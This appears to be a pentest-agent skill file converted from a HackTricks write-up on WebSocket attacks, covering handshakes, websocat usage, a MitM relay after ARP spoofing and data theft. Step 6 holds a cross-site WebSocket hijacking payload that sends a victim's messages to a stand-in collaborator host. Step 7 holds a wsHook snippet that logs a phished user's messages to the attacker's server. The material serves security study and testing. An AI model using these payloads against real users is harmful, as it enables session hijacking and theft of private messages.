---
id: challenge-websocket-attacks-138047
name: WebSocket Attacks
description: WebSocket connections are established through an initial HTTP handshake and are designed to be long-lived, allowing for bidirectional messaging at any time without the need for a transactional system. This makes WebSockets particularly advantageous for applications requiring low latency or server-initiated communication, such as live financial data streams.
category: web
triggers: [websocket attacks, sql_injection, unknown, websocket, attacks]
tools: [burpsuite, python, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-f998c6031776
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# WebSocket Attacks

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-f998c6031776.json` (`TECH-64B6D96E59CC3F10`)
**Source validation:** `imported`

## When to use

- WebSocket Attacks
- sql_injection
- Unknown

## Steps

### 1. Establishment of WebSocket Connections

A detailed explanation on establishing WebSocket connections can be accessed here. In summary, WebSocket connections are usually initiated via client-side JavaScript as shown below: The wss protocol signifies a WebSocket connection secured with TLS, whereas ws indicates an unsecured connection. During the connection establishment, a handshake is performed between the browser and server over HTTP. The handshake process involves the browser sending a request and the server responding, as illustrat

```bash
var ws = new WebSocket("wss://normal-website.com/ws");
```

**Expected:** HTTP/1.1 101 Switching Protocols Connection: Upgrade Upgrade: websocket Sec-WebSocket-Accept: 0FFP+2nmNIf/h+4BP36k9uzrYGk=

### 2. Establishment of WebSocket Connections (command 2)

A detailed explanation on establishing WebSocket connections can be accessed here. In summary, WebSocket connections are usually initiated via client-side JavaScript as shown below: The wss protocol signifies a WebSocket connection secured with TLS, whereas ws indicates an unsecured connection. During the connection establishment, a handshake is performed between the browser and server over HTTP. The handshake process involves the browser sending a request and the server responding, as illustrat

```bash
GET /chat HTTP/1.1
Host: normal-website.com
Sec-WebSocket-Version: 13
Sec-WebSocket-Key: wDqumtseNBJdhkihL6PW7w==
Connection: keep-alive, Upgrade
Cookie: session=KOsEJNuflw4Rd9BDNrVmvwBF9rEijeE2
Upgrade: websocket
```

**Expected:** HTTP/1.1 101 Switching Protocols Connection: Upgrade Upgrade: websocket Sec-WebSocket-Accept: 0FFP+2nmNIf/h+4BP36k9uzrYGk=

### 3. Linux console

You can use websocat to establish a raw connection with a websocket. Or to create a websocat server:

```bash
websocat --insecure wss://{target_ip}:8000 -v
```

### 4. Linux console (command 2)

You can use websocat to establish a raw connection with a websocket. Or to create a websocat server:

```bash
websocat -s 0.0.0.0:8000 #Listen in port 8000
```

### 5. MitM websocket connections

If you find that clients are connected to a HTTP websocket from your current local network you could try an ARP Spoofing Attack to perform a MitM attack between the client and the server.\ Once the client is trying to connect to you can then use:

```bash
websocat -E --insecure --text ws-listen:0.0.0.0:8000 wss://{target_ip}:8000 -v
```

### 6. Simple Attack

Note that when establishing a websocket connection the cookie is sent to the server. The server might be using it to relate each specific user with his websocket session based on the sent cookie. Then, if for example the websocket server sends back the history of the conversation of a user if a msg with "READY" is sent, then a simple XSS establishing the connection (the cookie will be sent automatically to authorise the victim user) sending "READY" will be able to retrieve the history of the con Documented artifact: websocket = new WebSocket('wss://your-websocket-URL') websocket.onopen = start websocket.onmessage = handleReply function start(event) { websocket.send("READY"); //Send the message to retreive confidential information } function handleReply(event) { //Exfiltrate the confidential information to attackers server fetch('https://your-collaborator-domain/?'+event.data, {mode: 'no-cors'}) }

### 7. Stealing data from user

Copy the web application you want to impersonate (the .html files for example) and inside the script where the websocket communication is occurring add this code: Now download the wsHook.js file from https://github.com/skepticfx/wshook and save it inside the folder with the web files.\ Exposing the web application and making a user connect to it you will be able to steal the sent and received messages via websocket:

```bash
//This is the script tag to load the websocket hooker

//These are the functions that are gonig to be executed before a message
//is sent by the client or received from the server
//These code must be between some  tags or inside a .js file
wsHook.before = function(data, url) {
    var xhttp = new XMLHttpRequest();
    xhttp.open("GET", "client_msg?m="+data, true);
    xhttp.send();
}
wsHook.after = function(messageEvent, url, wsObject) {
    var xhttp = new XMLHttpRequest();
    xhttp.open("GET", "server_msg?m="+messageEvent.data, true);
    xhttp.send();
    return messageEvent;
}
```

### 8. Stealing data from user (command 2)

Copy the web application you want to impersonate (the .html files for example) and inside the script where the websocket communication is occurring add this code: Now download the wsHook.js file from https://github.com/skepticfx/wshook and save it inside the folder with the web files.\ Exposing the web application and making a user connect to it you will be able to steal the sent and received messages via websocket:

```bash
sudo python3 -m http.server 80
```

## Placeholders to review

`GET`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
